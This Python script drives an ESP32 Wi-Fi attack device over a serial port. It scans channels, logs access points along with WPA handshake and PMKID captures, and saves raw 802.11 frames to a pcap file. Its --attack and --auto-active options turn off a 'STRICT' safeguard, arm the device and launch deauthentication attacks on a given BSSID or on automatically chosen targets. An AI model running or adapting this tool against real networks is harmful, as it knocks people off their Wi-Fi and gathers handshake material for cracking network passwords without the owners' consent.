#!/usr/bin/env python3
"""Drive the ESP32 over USB-UART (COM4) and print live diagnostics.

Use only while the Flipper is OFF or its FAP is closed: UART0 is shared.
"""

import argparse
import base64
import struct
import time

import serial


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", default="COM4")
    ap.add_argument("--baud", type=int, default=115200)
    ap.add_argument("--channel", type=int, default=1)
    ap.add_argument("--seconds", type=float, default=45)
    ap.add_argument("--attack", default=None,
                    help="BSSID to deauth after starting the scan")
    ap.add_argument("--auto-active", action="store_true",
                    help="STRICT OFF + ARM + AUTO ACTIVE instead of a manual target")
    ap.add_argument("--attack-delay", type=float, default=4.0,
                    help="seconds to wait for AP discovery before ATTACK")
    ap.add_argument("--pcap", default=None,
                    help="write forwarded 802.11 frames to this .pcap (linktype 127)")
    args = ap.parse_args()

    ser = serial.Serial()
    ser.port = args.port
    ser.baudrate = args.baud
    ser.timeout = 0.2
    ser.dtr = False
    ser.rts = False
    ser.open()

    def send(cmd):
        ser.write((cmd + "\n").encode("ascii"))
        ser.flush()
        print(f">>> {cmd}")

    pcap_file = None

    def write_pcap(channel, rssi, ts_ms, data):
        if pcap_file is None:
            return
        ts_sec = (ts_ms // 1000) & 0xFFFFFFFF
        ts_usec = ((ts_ms % 1000) * 1000) & 0xFFFFFFFF
        rt = bytearray(13)
        rt[2] = 13
        rt[4] = 0x28
        if channel == 14:
            freq = 2484
        elif channel >= 32:
            freq = 5000 + channel * 5
        else:
            freq = 2412 + (max(channel, 1) - 1) * 5
        rt[8] = freq & 0xFF
        rt[9] = (freq >> 8) & 0xFF
        rt[10] = 0x80
        rt[12] = rssi & 0xFF
        incl = 13 + len(data)
        pcap_file.write(struct.pack("<IIII", ts_sec, ts_usec, incl, incl))
        pcap_file.write(rt)
        pcap_file.write(data)

    if args.pcap:
        pcap_file = open(args.pcap, "wb")
        pcap_file.write(bytes([
            0xd4, 0xc3, 0xb2, 0xa1,  # magic
            0x02, 0x00, 0x04, 0x00,  # version
            0, 0, 0, 0,              # thiszone
            0, 0, 0, 0,              # sigfigs
            0xff, 0xff, 0x00, 0x00,  # snaplen
            0x7f, 0x00, 0x00, 0x00,  # linktype 127
        ]))
        print(f">>> PCAP {args.pcap}")

    time.sleep(0.5)
    send(f"CHANNEL {args.channel}")
    send("SCAN START")
    send("STATUS")
    if args.attack:
        time.sleep(args.attack_delay)
        send("STRICT OFF")
        send("ARM 300")
        send(f"ATTACK bssid={args.attack} ttl=300")
    elif args.auto_active:
        time.sleep(args.attack_delay)
        send("STRICT OFF")
        send("ARM 300")
        send("AUTO ACTIVE")

    started = time.time()
    last_status = 0.0
    try:
        while time.time() - started < args.seconds:
            line = ser.readline().decode("ascii", "replace").strip()
            if line:
                if line.startswith(("STATUS", "HS", "PMKID", "ERR", "RDY")):
                    print(f"{time.time() - started:6.1f}s  {line}")
                elif line.startswith("AP "):
                    fields = {}
                    for tok in line[3:].split():
                        if "=" in tok:
                            k, v = tok.split("=", 1)
                            fields[k] = v
                    ssid = ""
                    try:
                        ssid = base64.b64decode(fields.get("ssid", "")).decode(
                            "utf-8", "replace")
                    except Exception:
                        pass
                    print(
                        f"{time.time() - started:6.1f}s  AP {fields.get('bssid','?')} "
                        f"ch={fields.get('ch','?')} rssi={fields.get('rssi','?')} "
                        f"sec={fields.get('sec','?')} clients={fields.get('clients','?')} "
                        f"ssid='{ssid}'")
                elif line.startswith("FRAME"):
                    fields = {}
                    head = line.split(" data=", 1)[0]
                    for tok in head.split()[1:]:
                        if "=" in tok:
                            k, v = tok.split("=", 1)
                            fields[k] = v
                    if pcap_file is not None:
                        try:
                            payload = line.split(" data=", 1)[1]
                            raw = base64.b64decode(payload)
                            write_pcap(
                                int(fields.get("ch", 1)),
                                int(fields.get("rssi", -100)),
                                int(fields.get("ts", 0)),
                                raw,
                            )
                        except Exception as exc:
                            print(f"pcap frame error: {exc}")
                    print(f"{time.time() - started:6.1f}s  {head} data=<b64>")
            now = time.time()
            if now - last_status >= 2.0:
                send("STATUS")
                last_status = now
    except KeyboardInterrupt:
        pass
    finally:
        send("STOP")
        send("DISARM")
        send("SCAN STOP")
        ser.close()
        if pcap_file is not None:
            pcap_file.close()


if __name__ == "__main__":
    main()
